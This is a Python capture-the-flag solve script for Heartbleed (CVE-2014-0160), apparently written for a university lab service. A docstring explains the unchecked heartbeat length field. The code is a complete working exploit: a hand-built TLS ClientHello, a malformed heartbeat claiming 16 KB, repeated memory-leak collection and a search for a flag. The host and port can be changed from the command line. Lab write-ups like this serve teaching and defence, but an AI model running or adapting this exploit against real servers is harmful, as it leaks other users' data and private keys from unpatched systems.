r"""
My heart only bleeds for you -- Heartbleed (CVE-2014-0160).

    "A legacy internal service still runs on port 50021 ... it still
     advertises the heartbeat extension. Recover the flag from the service."
    Target: cns-test.idlab.uantwerpen.be:50021
    Hint:   not brute force -- think about what a TLS peer can ask the server
            to echo back, and how much data the server actually validates.

===================================================================
The bug
===================================================================
TLS has a "heartbeat" extension (RFC 6520): you send a HeartbeatRequest that
says "here are N bytes of payload, echo them back", and the server replies
with those same N bytes. The request looks like:

    [ type = 1 (request) ][ payload_length (2 bytes) ][ payload ][ padding ]

In the OpenSSL versions hit by Heartbleed, the server believed the
payload_length field WITHOUT checking it against how many bytes you actually
sent. So if we send a request that CLAIMS payload_length = 0x4000 (16384) but
include almost no real payload, the server:

    1. allocates a response buffer and
    2. copies 16384 bytes starting at our (tiny) payload

...reading far past our data, straight out of its own process memory, and
sends all of it back to us. That leaked memory can contain anything the
process recently touched: other users' requests, keys, and -- here -- the
flag the service keeps in memory.

It is not brute force: one (or a few) malformed heartbeats dump server RAM.

===================================================================
What this script does
===================================================================
1. Opens a raw TCP socket (we speak TLS by hand so we can send an illegal
   heartbeat; a normal TLS library would never let us).
2. Sends a ClientHello that advertises the heartbeat extension, so the
   server enables heartbeats for the connection.
3. Reads the server's handshake records (ServerHello, Certificate, ...) just
   far enough to know the handshake is up.
4. Sends the malformed HeartbeatRequest: type=request, claimed length 0x4000,
   but only ~a byte of real payload.
5. Reads the HeartbeatResponse record(s) -- up to ~16 KB of leaked memory --
   and scans every leak for the cns{...} flag. Repeats a few times because
   which memory you get back varies between heartbeats.

Pure standard library; no external deps. Run:  python3 solve.py
(Point it elsewhere with:  python3 solve.py <host> <port>)
"""
import socket
import struct
import sys
import re
import time

HOST = "cns-test.idlab.uantwerpen.be"
PORT = 50021

# --- ClientHello that advertises heartbeat. The server here ONLY accepts
#     TLS 1.2 (it sends a protocol_version alert for 1.0/1.1), so both the
#     record version and client_version are 0x0303. A broad cipher-suite list
#     plus the heartbeat extension (00 0f) at the end turns heartbeats on. ---
def client_hello():
    return bytes.fromhex(
        "16 03 03 00 dc 01 00 00 d8 03 03"
        "53 43 5b 90 9d 9b 72 0b bc 0c bc 2b 92 a8 48 97"
        "cf bd 39 04 cc 16 0a 85 03 90 9f 77 04 33 d4 de"
        "00 00 66 c0 14 c0 0a c0 22 c0 21 00 39 00 38 00 88"
        "00 87 c0 0f c0 05 00 35 00 84 c0 12 c0 08 c0 1c c0"
        "1b 00 16 00 13 c0 0d c0 03 00 0a c0 13 c0 09 c0 1f"
        "c0 1e 00 33 00 32 00 9a 00 99 00 45 00 44 c0 0e c0"
        "04 00 2f 00 96 00 41 c0 11 c0 07 c0 0c c0 02 00 05"
        "00 04 00 15 00 12 00 09 00 14 00 11 00 08 00 06 00"
        "03 00 ff 01 00 00 49 00 0b 00 04 03 00 01 02 00 0a"
        "00 34 00 32 00 0e 00 0d 00 19 00 0b 00 0c 00 18 00"
        "09 00 0a 00 16 00 17 00 08 00 06 00 07 00 14 00 15"
        "00 04 00 05 00 12 00 13 00 01 00 02 00 03 00 0f 00"
        "10 00 11 00 23 00 00 00 0f 00 01 01".replace(" ", ""))


def heartbeat_request(claim=0x4000):
    # type=1 (request), claimed payload_length = 16 KB, then just 1 real byte.
    # The server trusts `claim` and echoes that many bytes from its memory.
    hb = b"\x01" + struct.pack(">H", claim) + b"\x00"
    return b"\x18\x03\x03" + struct.pack(">H", len(hb)) + hb     # content type 24 = heartbeat


def recv_record(sock):
    """Read exactly one TLS record; return (content_type, body) or (None, None)."""
    hdr = recvn(sock, 5)
    if not hdr or len(hdr) < 5:
        return None, None
    ct, _, length = hdr[0], hdr[1:3], struct.unpack(">H", hdr[3:5])[0]
    return ct, recvn(sock, length)


def recvn(sock, n):
    buf = b""
    while len(buf) < n:
        try:
            chunk = sock.recv(n - len(buf))
        except socket.timeout:
            break
        if not chunk:
            break
        buf += chunk
    return buf


def one_attempt(host, port):
    s = socket.create_connection((host, port), timeout=10)
    s.settimeout(6)
    s.sendall(client_hello())

    # read handshake records until ServerHelloDone (type 14) or we stop getting data
    got_server = False
    deadline = time.time() + 6
    while time.time() < deadline:
        ct, body = recv_record(s)
        if ct is None:
            break
        if ct == 22:                 # handshake
            got_server = True
            if body and body[0] == 14:   # ServerHelloDone
                break
        elif ct == 21:               # alert -> server unhappy, stop
            break
    if not got_server:
        s.close()
        return b""

    # fire the malformed heartbeat and collect whatever comes back
    s.sendall(heartbeat_request())
    leaked = b""
    s.settimeout(6)
    deadline = time.time() + 6
    while time.time() < deadline:
        ct, body = recv_record(s)
        if ct is None:
            break
        if ct == 24:                 # heartbeat response = leaked memory
            leaked += body
        elif ct == 21:               # alert (patched server closes here)
            break
    s.close()
    return leaked


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else HOST
    port = int(sys.argv[2]) if len(sys.argv) > 2 else PORT
    print(f"[*] Heartbleeding {host}:{port}")

    flag = None
    all_leak = b""
    for i in range(1, 21):
        try:
            leak = one_attempt(host, port)
        except Exception as exc:
            print(f"[!] attempt {i}: {exc}")
            continue
        all_leak += leak
        print(f"[*] attempt {i}: leaked {len(leak)} bytes")
        m = re.search(rb"cns\{[^}]*\}", all_leak)
        if m:
            flag = m.group().decode(errors="replace")
            break

    if flag:
        print(f"\n[+] Flag: {flag}")
    else:
        print("\n[-] No flag seen. A sample of the leaked memory (printable runs):")
        for run in re.findall(rb"[ -~]{6,}", all_leak)[:40]:
            print("   ", run.decode())


if __name__ == "__main__":
    main()
